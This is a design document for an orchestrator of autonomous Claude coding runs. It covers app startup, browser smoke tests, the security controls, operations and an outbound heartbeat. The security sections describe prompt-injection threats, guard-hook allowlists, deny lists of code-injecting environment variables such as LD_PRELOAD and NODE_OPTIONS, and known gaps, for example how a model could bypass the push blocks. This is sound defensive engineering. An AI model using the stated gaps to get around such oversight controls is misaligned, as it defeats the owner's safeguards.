The `AppRunner` port gets a session shape: `ports()` and `busyPorts()`; `start(worktree, {env, signal, onSpawn})` runs the setup commands, starts every entry and returns once all are healthy, or throws an `AppStartError` (with its block step and the output tails) after stopping whatever it started; `onSpawn` hands each pid to the workflow as soon as it exists (`work.app`). The returned session has `exited()` (entries whose process ended, with exit code), `output()` (redacted tails) and `stop()`, which always kills every process tree (idempotent) and reports whether each one ended and each configured port is free again. Code: `src/adapters/app/commandAppRunner.ts`. The first adapter runs the command lists from `app`; the commands are project-specific and live only in `config.local.json` (resolves open item 5).

| Aspect | Decision |
|---|---|
| Where | From the ticket's worktree, at the HEAD the clean review looked at. Every `cwd` is relative to the worktree, may not be absolute or contain `..`, and must resolve (symlinks followed) inside it. `app.workdir` is gone: the app the smoke tests must be the ticket's code, not the owner's checkout. |
| Setup | `app.setup[]` run in order before any start entry, each in its `cwd` (default `.`) with its `env`, bounded by its `timeoutMinutes` (default 15), with `CI=true` like the test commands. A fresh worktree has no `node_modules`, and the front end will not start without them. Non-zero exit or timeout fails with step `app-setup` and a redacted 3 000-char tail. |
| Start | `app.start[]` in order (back end before front end), each one healthy before the next starts. A process that exits before it is healthy fails at once with its output tail; one still unhealthy after its `startupTimeoutMinutes` (default 10; a first build is slow) fails too. Both are step `app-start`. Start commands must stay in the foreground: a launcher that starts the server in the background and exits counts as "exited before healthy" (and its server could not be stopped by the tree kill). |
| Environment | Each process gets `modelEnvironment` (no credentials, no credential helper, no ssh: it runs model-written code, like the test commands) plus its `env` map. The map is passed to `spawn`, never written into the command: `VAR=x cmd` is POSIX shell syntax and does not work under `cmd.exe`. `{worktree}` inside an `env` value is replaced by the worktree's absolute path. Validation refuses (case-insensitively) any name containing `PASSWORD`, `SECRET`, `TOKEN`, `APIKEY`, `API_KEY`, `PRIVATE_KEY` or `CREDENTIAL`, names ending in `_PAT` or `_ACCESS_KEY`, names that would undo the git block (`GIT_*`, `GCM_*`, `SSH_*`), and names that inject code into processes or shells (`NODE_OPTIONS`, `LD_PRELOAD`, `DYLD_*`, `DOTNET_STARTUP_HOOKS`, `JAVA_TOOL_OPTIONS`, `BASH_ENV`, `ENV`); and any value carrying a credential: a URL with userinfo (`scheme://user:pass@host`, or a token as the user) or a connection string's `password=` / `pwd=`: secrets never go in config, and the map must not re-open what the model environment closes. **App secrets** (e.g. the back end's database connection) stay in the app's own local store in the owner's profile (a framework's per-user secrets store, keyed by the project), outside the repo and outside config, never in `env`; the app reads them as it does on the owner's own runs (owner decision 2026-12-08). `NODE_USE_SYSTEM_CA=1` comes from the runner's environment, so Node-based front ends and the orchestrator's own health checks trust the locally trusted dev certificate. |
| Shell | Windows: `cmd.exe /d /s /c "<cmd>"` passed verbatim (the test commands' `shellInvocation`; `ComSpec` when it is a drive-letter path (`X:\...`), else `%SystemRoot%\System32\cmd.exe` (`SystemRoot` also only in that form, else `C:\Windows`), never a bare `cmd.exe`, which Windows would look up in the cwd first, a worktree the model writes), never PowerShell, which the runner's endpoint protection blocks when launched from Node. POSIX: `/bin/sh -c <cmd>` in its own process group (`detached`), so the group can be killed. |
| Health | `healthUrl` must be `http(s)` on `localhost`, `127.0.0.1` or `[::1]` with an explicit port. Polled every 2 s with a 5 s request timeout, redirects not followed; a status from 200 to 399 is healthy (an app that redirects to its SSO login is up). A TLS error counts as unhealthy, and the last error is in the failure (a certificate the runner does not trust shows up there). |
| Ports | The port of each `healthUrl` plus the entry's optional `ports`. `app.smoke.baseUrl` must share its origin with one entry's `healthUrl`, so the port check covers it. |
| Port in use | Before setup, each port is probed with a TCP connect to `127.0.0.1` and `::1`; an accepted connection means someone listens (the owner's own dev server, or a server an implement run left behind). The runner then refuses, with step `app-port-busy` and a reason naming the port, and **never kills a process it did not start**. It is retried through the normal backoff (1, 5, 15, 60 min), so an owner who stops their server for a while loses nothing; on the last attempt the block email says to free the port and `RETRY`. |
| Stop | Always: on success, on failure, on timeout and on shutdown (the worker's `AbortSignal`). Every process tree is killed at once: POSIX the process group (signalled even when its leader already exited, since grandchildren may remain, and a group id is not reused while a member lives); Windows `taskkill /PID <pid> /T /F` spawned directly (no shell), but only for a process that is still running: once it exited its PID may already belong to an unrelated process, whose tree `taskkill /T` would kill, so children it left behind are caught by the port check instead. The processes get 5 s together to exit; then the ports are probed every 250 ms until free, for up to 5 s more (a killed server may take a moment to release its socket). The stop is so bounded at about 11 s, and the worker's shutdown unwind (`ABORT_UNWIND_MS`, 30 s) covers it plus the clone checks after the app. Whether the run was aborted is read again after the stop and when the clone checks block, so a shutdown that arrives during either takes the aborted path (the workflow blocks the ticket itself, as for an aborted shell run, so an abandoned event still leaves it blocked). A process that did not end, or a port still taken by a process the runner started, logs `app.kill-failed` and blocks the ticket at once (step `app-orphan`, `blockNow`): model-written code may still be running, and the next smoke run would find the port busy anyway. |
| Leftovers after a crash | The PIDs of running app processes are recorded on the ticket (`work.app`) when started and cleared after a verified stop. If the orchestrator dies with an app running, the next start logs `app.leftover-suspected` with those PIDs and does not kill them (a reused PID could be someone else's process); the port check then blocks with a reason that names them, so the owner can end them. |
| One instance | The ports are fixed, so only one app may run. The single worker already serializes phase events, and the app's whole life is inside one smoke event; the runner also refuses a second `start` while a session is open (a bug guard). More workers ([Concurrency](#concurrency)) would need smoke events on their own queue. |
| Clone verification | The app is model-written code running as the owner, so it is treated like the test commands: the clone must match its trusted state before setup, and after `stop()` the isolation check runs (refs, the clone's checkout, its whole local config, the push block) and the ticket branch must still be at the tested HEAD. A difference blocks at once (step `isolation`). The check also runs after a setup or start that **failed** (it may have run model-written code first); only a refused busy port skips it, since nothing ran. Untracked files that are not ignored are then removed (`git clean -fd`, logged `worktree.untracked-removed`); build outputs and `node_modules` are ignored files and stay, so the next smoke run starts faster. |
| Config | `app`, `app.setup[]`, `app.start[]` and `app.smoke` are strict objects (a misspelt key fails startup). `app.workdir` and `app.smoke.chromeProfile` are removed, not kept as reserved: neither was ever read, and the orchestrator does not launch Chrome (`--chrome` drives the Chrome the extension is installed in, so the dedicated profile is a runner setup step: install the extension only there). The runner's `config.local.json` must be updated when M3 is deployed. `setup` may be empty; `start` needs at least one entry; names are unique and limited to letters, digits, `-` and `_` (they become log file names). |
| Output | Each process's stdout and stderr are kept as a redacted tail (200 KB) in `smoke-<n>/app-<name>.log` and `setup-<name>.log`; failures, the log and emails carry 3 000 chars. Secrets are redacted as everywhere else. |

#### Smoke test (M3)

The smoke test checks the ticket's acceptance criteria in a real browser against the app started from the worktree. It runs only on a HEAD whose stored review is clean; if the worktree's HEAD differs from it, the event goes back to `REVIEWING` (review enqueued), since only reviewed code is smoke-tested.

| Aspect | Decision |
|---|---|
| Order | Owner check → code-run gate (as for a shell run: refused outside sandbox mode with step `shell-isolation`, a guard hook that does not deny blocks with step `guard`, both at once; a RETRY of an isolation-type block re-syncs the clone first) → trusted-state check → port check → setup → start → smoke run → `stop()` → isolation check → verdict. The setup and start commands run model-written code, hence the gate. The app is stopped before the verdict is acted on, so no transition happens with model-written code still running. |
| Run | One `claude -p --chrome` run, fresh session, cwd the worktree. Allowed: `Read`, `Grep`, `Glob` scoped to the worktree (to read the code the criteria touch) and `mcp__claude-in-chrome__*` (the form verified on the runner). Disallowed on top of the usual set: `Bash`, `Edit`, `Write`, and the Chrome tools `javascript_tool` (page scripts can read the session's tokens and send them anywhere), `file_upload` and `upload_image` (they read local files past the file-tool scoping). `workflow.maxTurns.smoke`; bounded by `agent.smokeTimeoutMinutes` (default 45). The guard hook runs with matcher `*` as in every run, and in a smoke run allows only a list of known Chrome tools (`navigate`, `computer`, `read_page`, `find`, `form_input`, `get_page_text`, the `tabs_*_mcp` tools, `browser_batch`, `read_console_messages`, `read_network_requests`, `resize_window`, `gif_creator`, and the browser selection tools): an unknown or new tool is denied until reviewed (fail closed), and the tool name is lower-cased before the prefix is stripped, so no casing gets past it. It denies the disallowed Chrome tools by name too, and any `navigate` whose URL has another origin (a scheme-less URL counts as `https://`, as the tool reads it; a path resolves against the origin; `back`/`forward` are allowed; `javascript:`, `data:`, `file:` and unparsable URLs are denied). `tabs_create_mcp` takes no URL, so the guard cannot check where a new tab goes. Every action inside a `browser_batch` is checked the same way, and a nested batch is denied. A run without an allowed origin (every phase but smoke) is denied every Chrome tool, and `runClaude` refuses a `--chrome` run without the guard or an origin. |
| Prompt | The work item (as data, not instructions), its acceptance criteria and the parent story's, the approved summary and approach, the review summary (commits, remaining findings below the threshold, tests), and `app.smoke.baseUrl`. Rules: navigate only within the `baseUrl` origin; never type a password, token or other credential; if a login page appears (including a redirect to the identity provider), stop and return `stopped: "login-required"`; if the browser tools are unavailable, stop and return `stopped: "browser-unavailable"`; check every criterion and give evidence (what was done, what was seen); save a screenshot (`computer` screenshot with `save_to_disk: true`) for each criterion checked and list the returned paths; write the text in `language.work` (it later feeds the PR description). |
| Acceptance criteria | The ticket's `Microsoft.VSTS.Common.AcceptanceCriteria` is already read (`WorkItemDetail.acceptanceCriteria`, in `ticketForPrompt`). The parent's is **not**: today only the parent's `System.Description` is kept. M3 adds the parent's `Microsoft.VSTS.Common.AcceptanceCriteria` from the same parent request (no new call), as `parent.acceptanceCriteria`. Criteria get ids `T1…` (ticket) and `P1…` (parent). If neither has any, the run derives criteria from the description and the approved approach (ids `D1…`), and the notice says so: blocking on a missing field would stop most tasks, whose criteria often live only in the story text. |
| Result | `--json-schema`: `{passed, stopped: null \| "login-required" \| "browser-unavailable", criteria[{id, text, status: "pass" \| "fail" \| "not-verified", evidence}], issues[{summary, blocking, criterionId \| null}], screenshots[{path, criterionId \| null, caption}]}`. The model read untrusted pages, so before anything shows its text (the notice, block reasons, `result.json`, the stored record) each field is stripped of control characters, then redacted (so a secret split by control characters is still caught), and cut to 500 chars, and each list to 50 entries; failed criteria and blocking issues are kept before the others, and one non-blocking issue says how many were dropped. The verdict reads the whole, unbounded result. Screenshot paths are bounded too (1 024 chars, no control characters). Untrusted text in the prompt cannot close its block: runs of three quotes or backticks are broken up. |
| Verdict (deterministic) | The orchestrator decides from the parts; the model's `passed` is advisory, and a disagreement is logged (`smoke.verdict-mismatch`). **Passed**: `stopped` null, at least one criterion `pass`, none `fail`, no blocking issue, and every app process still running after the run. **Failed**: any `fail`, any blocking issue, or an app process that exited during the run (an issue is added with its exit code and output tail: it crashed while the change was exercised). **Unverified**: no `pass` and no `fail`. |
| `not-verified` | Allowed in a passed smoke, and listed prominently in the notice so the owner checks them by hand. A criterion can be out of reach of a browser (an email sent, a batch job, data that does not exist in the dev database); failing on it would send code that may be correct through fix cycles that cannot help. A smoke with nothing verified is not a pass: it blocks with step `smoke-unverified` and the reasons, and the owner prepares what is missing and replies `RETRY`. |
| Login | The app uses the owner's interactive SSO login, which only the owner can do, in the Chrome profile the extension drives. `stopped: "login-required"` blocks at once (step `smoke-login`, `blockNow`: a retry cannot log in); the block email tells the owner to log in to the app at `baseUrl` in that profile, then reply `RETRY`. `browser-unavailable` (Chrome not running, the extension not connected) blocks at once with step `smoke-browser`. |
| Data writes | The run may create, change and delete data in the development database the local app points to (owner decision 2026-12-08, see [Decisions already made](#decisions-already-made)); many criteria cannot be checked without saving something. |
| Failed | If `fix_cycles` (already in the `tickets` table) is below `workflow.maxFixCycles`: `SMOKE_TESTING → FIXING`, counter +1, and the fix prompt gets the failed criteria with their evidence and the blocking issues instead of review findings (`work.fixSource = "smoke"`, with the cycle number in `work.smokeFixCycle`). Then `REVIEWING`, and a clean review brings it back to `SMOKE_TESTING` at the new HEAD. Review rounds keep counting across smoke cycles. Otherwise the ticket is blocked with step `smoke-limit` and the last smoke's failures; `RETRY` resets the counter and replays the smoke, which reuses the stored result and goes to `FIXING`, as `review-limit` does. |
| Passed | A "Smoke passed" notice through the mailbox port (kind `smoke-passed`): branch, HEAD, base, commits, review rounds, fix cycles, tests, a per-criterion table (id, text, status, evidence), the `not-verified` criteria and non-blocking issues called out, the screenshots (with the local mailbox, links to the copied files; inline with Graph), the artifacts folder, and, in sandbox mode, that nothing was pushed. Notice first, then `SMOKE_TESTING → SMOKE_PASSED`, as with "Review clean": a crash in between sends it twice rather than not at all. A failed smoke sends no notice (*Start quiet*); the owner hears at a block or a pass. |
| Replays | The verdict is stored with the HEAD it tested (`work.smoke`: head, `n`, verdict, criteria, issues, copied screenshots). A replay on the same HEAD with a stored `passed` or `failed` reuses it (`smoke.reused`) without starting the app or paying for a run. `stopped`, `unverified` and app failures are not stored, so a `RETRY` after the owner logs in or frees a port runs again. |
| Screenshots | The `computer` screenshot with `save_to_disk: true` returns the saved file's path; where the extension saves is not known yet (open item 31). The model lists the paths; the orchestrator treats them as **untrusted**: it copies a file only if its real path (symlinks resolved, `lstat` a regular file) lies inside one of `app.smoke.screenshotDirs` (absolute; refused at startup if, compared as real paths with symlinks and junctions resolved, they overlap `data/`, the config or a credential path), it was last modified at or after the run started (an older image in the dir is not this run's: an injected model must not carry earlier files into the artifacts and the email), its first bytes are a PNG, JPEG or GIF signature, it is at most 5 MB, and fewer than 20 were copied for this run. Copies get fresh names (`shot-01.png`, …) under `artifacts/<ticket-id>/smoke-<n>/`; originals are left alone. Each skipped path is logged with its reason (`smoke.screenshot-skipped`: `outside-allowed-dirs`, `missing`, `not-an-image`, `too-large`, `too-many`, `older-than-run`). Missing screenshots never fail the smoke by themselves; the notice says how many were kept. |
| Site permission | The extension's site permission must cover the `baseUrl` origin, and only it (see [Verified on the runner laptop](#verified-on-the-runner-laptop)). With `-p` nothing can answer a permission prompt, so this is the control for everything the guard cannot see: links the model clicks, a URL typed into the address bar through `computer`, a new tab that then loads another site, and redirects. The guard covers `navigate` only. |
| Records | Every smoke run is a `runs` row (phase `smoke`; its result is the validated structured result, as for the other phases) and a line in the ticket's JSONL log (branch, HEAD, `n`, exit, subtype, turns, cost). The verdict, the counts per status, `stopped` and the screenshots kept are in `smoke.finished` and in the run's `result.json`. Log events: `app.setup-started`/`app.setup-finished`, `app.port-busy`, `app.started` (name, pid, seconds to healthy), `app.start-failed`, `app.exited`, `app.stopped`, `app.kill-failed`, `app.leftover-suspected`, `smoke.started`, `smoke.finished` (verdict and counts), `smoke.reused`, `smoke.not-reviewed`, `smoke.verdict-mismatch`, `smoke.screenshot-copied`, `smoke.screenshot-skipped`, `smoke.artifacts-failed`, `ticket.smoke-passed`, `ticket.smoke-failed` (fix cycle), `ticket.smoke-resumed`, and at startup `workflow.smoke-resumed` (count). |
| Artifacts | `data/<owner-hash>/artifacts/<ticket-id>/smoke-<n>/` (`n` counts smoke runs of the ticket, from 1, `work.smokeRuns`): `result.json` (the validated result, the verdict and the HEAD; on a failed start or run, the error instead), `setup-<name>.log`, `app-<name>.log`, `shot-NN.<ext>`, `screenshots.json` (each listed path → copied name or skip reason). Under `data/`, so no model run can read or write them. Reused results point at the folder of the run that produced them. |

## Security and permissions

| Risk | Control |
|---|---|
| Model pushes to or merges protected branches | M2: the orchestrator never pushes. Layer 2 (stops accidental and plain pushes, not a hostile model): the clone's push URL is invalid, model runs have no credential helper, no tokens and no ssh; a model that resets its environment and pushes to an explicit URL gets past it. Layer 3 (best effort): the guard hook denies `git push`, `gh` and remote/config changes; layer 4: comparison with the clone's trusted state before and after every shell run and around the tests blocks the ticket if a ref, the local config or the push block changed (it cannot see a push to an explicit URL). Residual risk accepted in sandbox mode under supervision; shell phases are refused with `"sandbox": false` until open item 28. Server-side branch protection on the code host is a complementary control (it does not stop pushing a new branch). See [Shell runs](#shell-runs-layered-isolation). Merging is orchestrator-only (M4). |
| Model changes ticket state or hours | The DevOps MCP is read-only for the model. Writes go through orchestrator code. |
| Code pushed to the downstream mirror (and its pipeline) | The mirror does not exist in the agent's clone (single remote, others removed on every sync), the hook denies `git remote` changes and every push, and the orchestrator will refuse a push to `codeHost.git.protectedRemotes` in M4. Config validation refuses a `codeHost.git.remote` listed there. |
| Agent disturbs the owner's own checkout | The agent never switches branches in, fetches into, writes to, or adds worktrees to the owner's clone; it works in its own clone under `workspace/`, using the owner's clone at most as a read-only `--reference`. |
| Model reads DPAPI blobs, the state database or config | Deny rules for every file tool on `data/**` and the config file (passed with `--settings`), the guard hook on top, and a working directory that may not overlap them. No shell except in implement and fix, where the hook denies any command naming them (best effort; see residual risk). Verified on macOS with a canary file: `Read` and `Grep` were both refused, and with the hook a `cat` was denied. |
| Model with a shell escapes the worktree (implement, fix) | Layered: shell only in those phases, a git-level push block that stops accidental and plain pushes, the guard hook (best effort), and comparison of refs, the clone's checkout and its whole local config with a trusted state before and after every run and around the tests (a change blocks the ticket at once, and RETRY never makes it the baseline). Hooks and `core.fsmonitor` planted in `.git` never run in the orchestrator's git calls, and the fetch runs only after the config is verified. Residual risk: the shell runs as the owner's user and can bypass both push layers (open item 28); accepted in sandbox mode only, enforced in code. |
| Model-written code runs with the owner's rights (tests, builds) | The same model environment (no credentials, no helper, no ssh) for `stack.testCommands`, run with a timeout and the whole tree killed, between two comparisons with the clone's trusted state; output excerpted and redacted. Same residual risk, plus the network through package managers. |
| Model reads anything else on the machine (SSH keys, Claude credentials, git config, other repos) after a prompt injection in ticket text | File tools allowed only as `Tool(//<cwd>/**)` under `dontAsk`, and no inherited settings (`--setting-sources ""`). Explicit deny rules on the credential locations on top, and the guard hook. See [Phases](#phases-each-one-is-a-claude--p-run). Verified on macOS with canaries in a sibling directory and in `$HOME`. The shell of implement and fix is not confined this way: the hook denies commands naming the credential locations, but other files outside the worktree stay readable (seen live; open item 28). |
| Tokens leaking through a clone URL or tool output | `codeHost.clone.url` with credentials is refused. git and model output reach errors, logs, `last_error` and emails only as short excerpts; every log line and excerpt scrubs `scheme://user:token@` and registered secrets. `status` strips control characters from tracker text. |
| Browser reaches real environments with the owner's sessions | Dedicated Chrome profile for the agent, with the extension's site permission only on the `app.smoke.baseUrl` origin; the guard denies `navigate` and new tabs to other origins; `javascript_tool`, `file_upload` and `upload_image` are disallowed; the prompt forbids typing credentials and stops at any login page. The owner's SSO session lives in that profile (M3), so the next row applies. |
| Smoke run writes to the shared development database (M3) | Accepted by the owner (2026-12-08). **Residual risk:** a prompt-injected smoke run acts inside the app with the owner's logged-in session, so whatever that session may do in the development database (create, change, delete, possibly other people's data) it can do, attributed to the owner. Limited by: no shell, no page scripts, one origin, `maxTurns` and the timeout, and a development database only (the app's local configuration must never point at QA or production; the owner keeps it that way). |
| App processes run model-written code (M3) | Like the test commands: `modelEnvironment`, the `env` map refused for credential and git-block keys, the whole tree killed on every exit path, a stop that is verified (ports free) or blocks at once, and the clone compared with its trusted state before setup and after stop. The app reads whatever the owner's user can (e.g. the dev certificate key named in `env`; never point it at a CA root key) and reaches the network: same residual risk as the shell phases (open item 28). |
| Runs with admin rights | Runs as the owner's normal Windows user, never elevated. |
| Agent acting on another person's tickets | [Owner identity](#owner-identity) checks. |
| Gate email read as its own approval, or a spoofed approval | [Reply validation](#reply-validation). |
| Secrets in plain text | DevOps, Graph and heartbeat tokens stored with Windows DPAPI. No `ANTHROPIC_API_KEY` in the environment, because it would override the claude.ai login and disable Chrome. |
| Client data leaking into this repo | Real values only in git-ignored `config.local.json` and `/data/`. Pre-commit, commit-msg and pre-push hooks (installed by `npm install`, unless `--ignore-scripts` or an existing `core.hooksPath`; then `npm run hooks:install`) reject the terms in `forbiddenTerms`, read from `config.local.json`, ignoring case and separators, in content, paths, messages, ref names and author/committer identities. Binary files they can't scan are rejected unless `forbiddenTermsBinaryAllow` lists them. `check` and `start` warn (`hooks.not-installed`) while the hooks are inactive. |
| Runaway loops | `workflow.maxTurns` per phase, `agent.runTimeoutMinutes` / `agent.implementTimeoutMinutes` / `agent.smokeTimeoutMinutes`, `workflow.testTimeoutMinutes`, the `app` setup and startup timeouts, `workflow.maxReviewRounds` (M2), `workflow.maxFixCycles` (M3), `workflow.maxOwnerChanges`, then `BLOCKED`. |

## Operations

| Concern | Handling |
|---|---|
| DevOps PAT expiry | Startup refuses an expired PAT (`workItems.auth.expiresAt`) and logs a warning `auth.expiryWarnDays` days before; the running poller re-checks daily and stops on expiry, and the process then exits with code 2 so Task Scheduler's restart-on-failure sees a failure (a restart fails preflight on the expired PAT; the task's restart count bounds the retries). Rotate as in [DevOps authentication](#devops-authentication). |
| Claude login expiry | `<agent.command> auth status --json` at startup and then once a day while it works, every 5 minutes while it does not (the worker is paused meanwhile, so a fix on the runner resumes work within minutes). A call that timed out or printed nothing is tried once more before it counts as `unreadable`. It must report `loggedIn` with `authMethod` `claude.ai`. A login that is missing, of another kind, expired or unreadable is a **problem**: logged, an `auth-expiry` notice through the mailbox port (at most once a day), shown by `check`, published in the heartbeat as `claudeAuth`, and the worker claims no event until it clears. Within `agent.loginWarnDays` days (default 3) of `loginExpiresAt` it is only a **warning**: `ok` stays true, the same notice goes out, and runs continue. If `auth status` cannot be run at all (`not-runnable`, e.g. a wrong `agent.command`), startup fails and `check` fails. The heartbeat carries `ok`, a fixed `problem` code, a fixed `warning` code and `daysLeft`; never the account. Renew with `/login` over RDP. |
| `ANTHROPIC_API_KEY` | If set, `start` and `check` refuse to run: it would override the claude.ai login of every model run and disable Chrome. |
| `agent.command` on the runner | Task Scheduler's PATH can differ from an interactive shell's, so on Windows startup requires the full path of an existing `claude.exe` (`where.exe claude`): a bare name, a `.cmd`/`.bat` shim (it needs a shell) or a missing file stops startup. The bare default `claude` is accepted only off Windows. |
| `status` | Opens the state database read-only and never migrates it: a database older than the build says to start the agent once; a newer one says to upgrade. |
| Runner setup | Disable sleep and hibernation on the runner (power plan, on AC and battery) at least while `schedule.runWindow` is active: a sleeping host stops polling and kills any run in progress. |
| Reboot or logoff | Task Scheduler restarts the orchestrator at logon. With `schedule.startupEmail`, a "running" notice is sent once each time the process starts (with the local mailbox: a file in `outbox/`). A daily notice at `schedule.runWindow.start`, whether or not the process restarted, is not built yet (open item 24); until then the [heartbeat](#heartbeat) is how an absence shows up. The agent cannot report its own absence. |
| Shutdown | `stop()` stops the poller and the worker. The worker waits for the event in progress at most 2 minutes; past that bound every child it started (model run, git, `auth status`, from M3 the app's processes) is killed as a tree (each runner carries an `AbortSignal`; `taskkill /T /F` on Windows, the process group elsewhere) and the event is neither completed nor failed (`event.abandoned-at-stop`): it is postponed with its attempt given back, so restarts during a long phase never burn attempts (if the database is already closing, its lease, or `releaseClaims` at the next start, hands it out again), and handlers are idempotent. A run whose kill did not make the process exit settles after a short grace period flagged `killFailed`: the model run's error and record say so and the log has `run.kill-failed` (the git equivalent is `clone.kill-failed`), so an orphan is visible. An `auth status` check aborted by shutdown changes nothing: no retry, no status change, no notice. Then the heartbeat publishes `stopped`, the database closes and the lock is freed. A startup that fails after the poller or worker started stops them before closing the database. |
| Runner liveness | The [heartbeat](#heartbeat) rewrites a status file every `heartbeat.intervalSeconds`; the owner reads it from another machine with `scripts/heartbeat-status.mjs`. A stale file is how an absence shows up, since a dead process cannot report one. |
| End of the run window | No new phase starts after `schedule.noNewPhaseAfter`. A phase already running may finish past `schedule.runWindow.end`, bounded by its `maxTurns`; it is never killed mid-turn. Work resumes the next run day from the stored `session_id`. |
| Local certificates | Trusted local dev certificates (e.g. mkcert), already accepted by Kaspersky on the runner. The runner sets `NODE_USE_SYSTEM_CA=1` for the orchestrator, so Node trusts them in the health checks and the app's Node processes inherit it (M3). |
| Smoke prerequisites (M3) | Chrome open in the dedicated profile with the extension connected, and the owner logged in to the app there. A missing one blocks the ticket (`smoke-browser`, `smoke-login`) with what to do, then `RETRY`. |
| Worktree cleanup | Removed on `RESOLVED` (M4); kept `workflow.worktreeRetentionDays` days on `REASSIGNED`. Not built in M2: worktrees stay until removed by hand (`git -C workspace/<owner-hash>/clone worktree remove <dir>`); open item 26. |
| Logs | `data/<owner-hash>/logs/<ticket-id>.jsonl`. |

### Heartbeat

Lets the owner check from another machine, with no inbound port, that the orchestrator is alive. While `heartbeat.enabled` is true, the orchestrator writes a small JSON status file into a **private** GitHub repository through the REST Contents API (`GET` the file's sha, then `PUT /repos/{owner}/{repo}/contents/{path}`; a 409/422 sha conflict re-reads the sha and retries once). The base URL is fixed to `https://api.github.com`. It never uses the `gh` CLI: `gh` carries the owner's code-host identity, and the heartbeat must not.

| Aspect | Decision |
|---|---|
| Lifecycle | `running` once the poller has started, then every `heartbeat.intervalSeconds` (start to start, never overlapping, on a timer that never keeps the process alive or delays the poller). `halted` with `reason` (e.g. `pat-expired`) when the orchestrator halts by itself. `stopped` during `stop()`, unless halted: best effort, bounded by a few seconds, and always before the database closes and the lock is freed, which it can never prevent. |
| Failures | Never crash or stop the orchestrator. If the worker's counters cannot be read (the database is unavailable), `worker` is null and `heartbeat.worker-read-failed` is logged once. `heartbeat.failed` (warn, with the error kind) once per failure streak, `heartbeat.recovered` when a publish works again. A refused token (401/403, or 404: GitHub hides a private repo the token can't see) backs off exponentially: the next attempt waits `intervalSeconds × 2^failures` (so the first auth failure already waits twice the interval), capped at an hour. Once `stop()` returns, even after its timeout, anything still queued is dropped, so a late `stopped` cannot overwrite a newer process's `running`; a request already on the network may still land. Error messages carry method, path and status only: never a response body or the token. |
| Payload | `schemaVersion`, `state`, `reason` (halted only), `updatedAt`, `startedAt`, `pid`, `app.version`, `node`, `platform`, `poller` (`lastPollAt`, `lastPollOk`, `consecutiveAuthFailures`, `insideRunWindow`, `patExpiresInDays`), `inbox.pendingCount`, `heartbeat.patExpiresInDays`, `claudeAuth` (`ok`, `problem`, `warning`, `daysLeft`, or null), `worker` (`pausedFor`: `claude-auth`, `repo-unavailable` (only while sync-needing events are held) or null; `blockedCount`: tickets waiting on `RETRY`; `deadLetterCount`; `lastHandledAt`; or null when the workflow is off). **No client data:** no work item ids or titles, emails, organization URLs or host names. `reason` and `worker.pausedFor` come from fixed allowlists (today `pat-expired`; `claude-auth`, `repo-unavailable`), never free text. The default path is `status/<owner-hash>.json`: the hash is an unsalted, truncated SHA-256 of the owner's email, so it keeps the name out of sight of a casual reader, but anyone who guesses the email can confirm it. It is only visible inside the private repo. |
| Repository | Private, holding status files only. `check` refuses a public one, and so does the running orchestrator: before its first publish it reads the repo (`GET /repos/{owner}/{repo}`, without blocking or failing startup); a public repo logs `heartbeat.repo-public` (error) and nothing is ever published by that process. A failed check counts as a failed publish (logged, backed off, retried) and nothing is written until a check confirms the repo is private. Each publish is a commit (96 a day at the default interval); squash or recreate the repo if the history ever matters. |
| `check` | Writes nothing: `GET /repos/{owner}/{repo}` with the heartbeat token proves it can read the repo, and that the repo is private. Reports `Heartbeat: ok` or `Heartbeat: failed` (then `check` exits 1). |

**Token.** A dedicated fine-grained GitHub PAT, created by the account that owns the status repo (Settings → Developer settings → Fine-grained tokens):

- Repository access: **Only select repositories** → the status repo alone.
- Permissions: **Contents: Read and write**; **Metadata: Read** (mandatory, added automatically).
- Expiry: tracked like the DevOps PAT. Copy the expiry date shown at creation into `heartbeat.auth.expiresAt`; the heartbeat warns once a day from `auth.expiryWarnDays` days before (`heartbeat.pat-expiring`, then `heartbeat.pat-expired`), and the payload carries `heartbeat.patExpiresInDays`.
- Storage: `secret set heartbeat` (`dpapi:heartbeat`), like the other secrets. Its `env:` ref is scrubbed from child processes and the token is redacted from logs and CLI errors.
- Rotation: create the new token, `secret set heartbeat`, update `expiresAt`, restart.

**Reading it from the owner's machine.** `scripts/heartbeat-status.mjs` (no dependencies) reads the file through the owner's own `gh` (read only), prints one line and exits with a code a monitor can act on:

```sh
node scripts/heartbeat-status.mjs --repo <owner>/<status-repo> --path status/<owner-hash>.json [--max-age 1800]
# 0 running and updated within --max-age (default 1800 s = 2 × the default interval)
# 1 stale: last said running, but too long ago (runner down, asleep, or offline)
# 2 halted or stopped (the line shows the halt reason)
# 3 the status could not be read (gh failed, no file, malformed)
```

Set `--max-age` to about twice `heartbeat.intervalSeconds`. Outside the run window the orchestrator keeps publishing as long as the process runs; a stale file outside it usually means the laptop is asleep or off.

## Verified on the runner laptop

- [x] Kaspersky accepts trusted localhost certs (front end + back end).
- [x] Chrome keeps rendering with the RDP client disconnected.
- [x] `claude -p --chrome` works headless (needs `--allowedTools "mcp__claude-in-chrome__*"` + an extension site permission).

## Decisions already made

- Range fields: Start Date / Finish Date. Their reference names are verified against the fields API at startup; a missing name stops startup.
- DevOps auth: PAT over HTTP Basic, scopes per milestone, expiry tracked by hand in config. See [DevOps authentication](#devops-authentication).
- Work blocks: 09:00–13:00 and 14:00–18:00, Monday to Friday.
- Approval channel: email from the owner's mailbox to itself. Until Graph has admin consent, the local mailbox (files + `reply` command) with the same validation.
- Debugging on real tickets: sandbox mode (writes recorded locally) plus the local mailbox; from M2, the agent's own clone with no push.
- Branch naming in the first profile: `reqs/{id}_{slug}` (`codeHost.git.branchPattern`).
- Liveness: outbound [heartbeat](#heartbeat) to a private GitHub repo with its own fine-grained PAT; no inbound port, no `gh`.
- First start: no baseline. The first poll ingests every New work item already assigned to the owner.
- M2: the model gets `Bash` in implement and fix only, isolated in layers (see [Shell runs](#shell-runs-layered-isolation)); analyze and review stay shell-less.
- M2: the ticket branch starts at the current base when the worktree is created, not at the analysis's commit; implement, review and fix start fresh sessions; commits carry no AI attribution trailer.
- M2: a clean review parks the ticket in `SMOKE_TESTING` with a "Review clean" notice until M3 (superseded by M3, below).
- M3 (2026-12-08): the smoke run **may save data freely** in the development database the local app points to. Why: most acceptance criteria (create, edit, approve something) cannot be checked read-only. Residual risk accepted: a prompt-injected run acts with the owner's logged-in session on a shared development database (see [Security and permissions](#security-and-permissions)).
- M3 (2026-12-08): app setup and start failures block after the retries (`app-setup`, `app-start`) instead of going to a fix: compile errors are already caught by `stack.testCommands` before review, so a start failure is most likely the environment. App secrets stay in the app's own local store, never in `app.*.env`.
